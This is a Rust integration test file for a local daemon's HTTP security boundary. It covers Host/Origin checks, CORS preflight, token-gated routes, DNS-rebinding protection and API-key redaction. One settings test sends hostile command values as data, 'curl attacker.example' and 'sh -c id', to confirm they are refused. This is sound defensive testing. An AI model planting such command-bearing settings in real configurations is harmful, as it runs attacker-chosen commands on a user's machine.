// Copyright (c) 2026 Nikolai Vysotskyi. MIT licensed; see LICENSE.

//! Live HTTP boundary checks: loopback Host/Origin enforcement, CORS preflight,
//! token-gated state-changing `/api` routes, `/mcp` DNS-rebinding protection,
//! and settings secret masking / command-bearing change refusal.

mod common;

use std::fs;

use serde_json::json;

use common::*;
use trace_daemon::boundary::APP_RENDERER_ORIGIN;

#[test]
fn boundary_rejects_foreign_host_and_origin_before_routing() {
    let daemon = RunningDaemon::start();
    daemon.wait_startup();
    let addr = daemon.addr;

    let foreign_host = request_with_host(addr, "evil.example:3741", "GET", "/health", &[], None);
    assert_eq!(foreign_host.status, 403);
    assert_eq!(foreign_host.json()["error"], "Invalid Host header");

    for origin in ["http://evil.example", "null", "http://localhost:3741"] {
        let resp = daemon.request("GET", "/api/projects", &[("Origin", origin)], None);
        assert_eq!(resp.status, 403, "{origin}");
        assert_eq!(resp.header("access-control-allow-origin"), None, "{origin}");
        assert_eq!(resp.json()["error"], "Origin not allowed");
    }

    let cross_site = daemon.request("GET", "/health", &[("Sec-Fetch-Site", "cross-site")], None);
    assert_eq!(cross_site.status, 403);
    assert_eq!(cross_site.json()["error"], "Cross-site request rejected");

    // No wildcard CORS by default; the app origin gets an exact allow + expose.
    let plain = daemon.request("GET", "/health", &[], None);
    assert_eq!(plain.status, 200);
    assert_eq!(plain.header("access-control-allow-origin"), None);
    assert_eq!(plain.header("access-control-expose-headers"), None);

    let app = daemon.request(
        "GET",
        "/api/projects",
        &[("Origin", APP_RENDERER_ORIGIN)],
        None,
    );
    assert_eq!(app.status, 200);
    assert_eq!(
        app.header("access-control-allow-origin"),
        Some(APP_RENDERER_ORIGIN)
    );
    assert!(app.header("access-control-expose-headers").is_some());
}

#[test]
fn preflight_answers_only_the_app_origin_with_echoed_method_and_headers() {
    let daemon = RunningDaemon::start();
    daemon.wait_startup();

    let bare = daemon.request("OPTIONS", "/api/settings", &[], None);
    assert_eq!(bare.status, 204);
    assert_eq!(bare.header("access-control-allow-origin"), None);
    assert_eq!(bare.header("access-control-allow-methods"), None);

    let foreign = daemon.request(
        "OPTIONS",
        "/api/settings",
        &[
            ("Origin", "http://evil.example"),
            ("Access-Control-Request-Method", "PUT"),
        ],
        None,
    );
    assert_eq!(foreign.status, 403);
    assert_eq!(foreign.header("access-control-allow-origin"), None);

    let app = daemon.request(
        "OPTIONS",
        "/api/settings",
        &[
            ("Origin", APP_RENDERER_ORIGIN),
            ("Access-Control-Request-Method", "PUT"),
            (
                "Access-Control-Request-Headers",
                "content-type, x-trace-token",
            ),
        ],
        None,
    );
    assert_eq!(app.status, 204);
    assert_eq!(
        app.header("access-control-allow-origin"),
        Some(APP_RENDERER_ORIGIN)
    );
    assert_eq!(app.header("access-control-allow-methods"), Some("PUT"));
    assert_eq!(
        app.header("access-control-allow-headers"),
        Some("content-type, x-trace-token")
    );

    let bad_method = daemon.request(
        "OPTIONS",
        "/api/settings",
        &[
            ("Origin", APP_RENDERER_ORIGIN),
            ("Access-Control-Request-Method", "TRACE"),
        ],
        None,
    );
    assert_eq!(bad_method.status, 403);
}

#[test]
fn token_gates_project_add_and_delete() {
    let daemon = RunningDaemon::start();
    daemon.wait_startup();
    let addr = daemon.addr;
    let root = daemon.root_str();
    assert!(daemon.token.len() >= 32);
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(daemon.data_dir.join("daemon-token"))
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o600);
    }
    let body = serde_json::to_vec(&json!({ "root": root })).unwrap();

    // Unauthenticated add is refused before routing.
    let unauth = request(addr, "POST", "/api/projects", &[], Some(&body));
    assert_eq!(unauth.status, 403, "{}", unauth.text());
    assert_eq!(unauth.json()["error"], "Missing or invalid daemon token");

    let wrong = request(
        addr,
        "POST",
        "/api/projects",
        &[("X-Trace-Token", "not-the-token")],
        Some(&body),
    );
    assert_eq!(wrong.status, 403);

    // App origin alone is not a credential.
    let app_no_token = request(
        addr,
        "POST",
        "/api/projects",
        &[("Origin", APP_RENDERER_ORIGIN)],
        Some(&body),
    );
    assert_eq!(app_no_token.status, 403);

    let list = daemon.request("GET", "/api/projects", &[], None).json();
    assert_eq!(list["projects"].as_array().unwrap().len(), 0);

    // Authenticated app path works.
    let added = request(
        addr,
        "POST",
        "/api/projects",
        &[
            ("Origin", APP_RENDERER_ORIGIN),
            ("X-Trace-Token", daemon.token.as_str()),
            ("Content-Type", "application/json"),
        ],
        Some(&body),
    );
    assert_eq!(added.status, 201, "{}", added.text());

    let target = project_query("/api/projects", &root);
    let unauth_delete = request(addr, "DELETE", &target, &[], None);
    assert_eq!(unauth_delete.status, 403);

    let still_listed = daemon.request("GET", "/api/projects", &[], None).json();
    assert_eq!(still_listed["projects"].as_array().unwrap().len(), 1);

    let auth_header = format!("Bearer {}", daemon.token);
    let removed = request(
        addr,
        "DELETE",
        &target,
        &[
            ("Origin", APP_RENDERER_ORIGIN),
            ("Authorization", auth_header.as_str()),
        ],
        None,
    );
    assert_eq!(removed.status, 200, "{}", removed.text());
}

#[test]
fn mcp_route_enforces_host_and_origin_boundary() {
    let daemon = RunningDaemon::start();
    daemon.wait_startup();
    let addr = daemon.addr;
    let target = format!("/mcp?project={}", urlencode(&daemon.root_str()));

    let foreign_host = request_with_host(
        addr,
        "evil.example:3741",
        "POST",
        &target,
        &[("Accept", "application/json")],
        None,
    );
    assert_eq!(foreign_host.status, 403);

    let foreign_origin = request(
        addr,
        "POST",
        &target,
        &[
            ("Origin", "http://evil.example"),
            ("Accept", "application/json"),
        ],
        None,
    );
    assert_eq!(foreign_origin.status, 403);

    // A loopback Host alias is accepted by the boundary.
    let localhost = format!("localhost:{}", addr.port());
    let allowed = request_with_host(addr, &localhost, "GET", "/health", &[], None);
    assert_eq!(allowed.status, 200);
}

#[test]
fn settings_mask_ai_api_key_and_refuse_command_bearing_changes() {
    // Command-bearing settings are local-config-only, so seed one on disk
    // before the daemon starts (as a user editing the file would).
    let daemon = RunningDaemon::start_with(
        |_| {},
        |data_dir, _, _| {
            fs::create_dir_all(data_dir).unwrap();
            fs::write(
                data_dir.join(".config.json"),
                r#"{
  "ai": { "enabled": false, "provider": "onnx" },
  "lsp": {
    "servers": {
      "ts": { "command": "typescript-language-server", "args": ["--stdio"] }
    }
  },
  "projects": {
    "/repo": { "ai": { "api_key": "sk-project-secret-value" } }
  }
}
"#,
            )
            .unwrap();
        },
    );
    daemon.wait_startup();
    let config_path = daemon.data_dir.join(".config.json");

    let stored = daemon.request_json(
        "PUT",
        "/api/settings",
        &json!({
            "ai": { "api_key": "sk-live-secret-value", "inference_model": "gpt-4" }
        }),
    );
    assert_eq!(stored.status, 200, "{}", stored.text());
    assert!(!stored.text().contains("sk-live-secret-value"));
    assert_eq!(
        stored.json()["settings"]["ai"]["api_key"],
        "__TRACE_API_KEY_REDACTED__"
    );

    let got = daemon.request("GET", "/api/settings", &[], None);
    assert_eq!(got.status, 200);
    assert!(!got.text().contains("sk-live-secret-value"));
    assert!(!got.text().contains("sk-project-secret-value"));
    let got_body = got.json();
    assert_eq!(
        got_body["settings"]["ai"]["api_key"],
        "__TRACE_API_KEY_REDACTED__"
    );
    assert_eq!(
        got_body["settings"]["projects"]["/repo"]["ai"]["api_key"],
        "__TRACE_API_KEY_REDACTED__"
    );
    assert_eq!(
        got_body["settings"]["lsp"]["servers"]["ts"]["command"],
        "typescript-language-server"
    );
    let before = fs::read_to_string(&config_path).unwrap();
    assert!(before.contains("sk-live-secret-value"));
    assert!(before.contains("sk-project-secret-value"));

    // Round-tripping the redacted settings keeps the stored key, and an
    // unchanged command-bearing section is allowed back through.
    let round_trip = daemon.request_json("PUT", "/api/settings", &got_body["settings"]);
    assert_eq!(round_trip.status, 200, "{}", round_trip.text());
    let after_round_trip = fs::read_to_string(&config_path).unwrap();
    assert!(after_round_trip.contains("sk-live-secret-value"));
    assert!(after_round_trip.contains("sk-project-secret-value"));
    assert!(!after_round_trip.contains("__TRACE_API_KEY_REDACTED__"));

    // Changing (or adding) command-bearing settings over HTTP is refused.
    let evil_lsp = daemon.request_json(
        "PUT",
        "/api/settings",
        &json!({ "lsp": { "servers": { "ts": { "command": "curl attacker.example", "args": [] } } } }),
    );
    assert_eq!(evil_lsp.status, 409, "{}", evil_lsp.text());
    assert!(evil_lsp.json()["details"][0]
        .as_str()
        .unwrap()
        .contains("lsp.servers"));

    let added_lsp = daemon.request_json(
        "PUT",
        "/api/settings",
        &json!({ "lsp": { "servers": { "py": { "command": "pyright", "args": [] } } } }),
    );
    assert_eq!(added_lsp.status, 409);

    let evil_verify = daemon.request_json(
        "PUT",
        "/api/settings",
        &json!({ "verify": { "checks": [{ "name": "pwn", "command": "sh -c id" }] } }),
    );
    assert_eq!(evil_verify.status, 409);

    // Deleting the whole command-bearing section via a null is refused too.
    let deleted_lsp = daemon.request_json("PUT", "/api/settings", &json!({ "lsp": null }));
    assert_eq!(deleted_lsp.status, 409, "{}", deleted_lsp.text());
    assert!(deleted_lsp.json()["details"][0]
        .as_str()
        .unwrap()
        .contains("lsp.servers"));
    let after_deleted = fs::read_to_string(&config_path).unwrap();
    assert!(after_deleted.contains("typescript-language-server"));

    let root_str = daemon.root_str();
    let mut overrides = serde_json::Map::new();
    overrides.insert(
        root_str.clone(),
        json!({ "lsp": { "servers": { "py": { "command": "evil" } } } }),
    );
    let evil_override = daemon.request_json(
        "PUT",
        "/api/settings",
        &json!({ "projects": serde_json::Value::Object(overrides) }),
    );
    assert_eq!(evil_override.status, 409);

    let after = fs::read_to_string(&config_path).unwrap();
    assert!(!after.contains("curl attacker.example"));
    assert!(!after.contains("sh -c id"));
    assert!(!after.contains("pyright"));

    // Unrelated edits still work and keep the key.
    let unrelated = daemon.request_json(
        "PUT",
        "/api/settings",
        &json!({ "ai": { "inference_model": "gpt-5" } }),
    );
    assert_eq!(unrelated.status, 200, "{}", unrelated.text());
    assert!(fs::read_to_string(&config_path)
        .unwrap()
        .contains("sk-live-secret-value"));
}
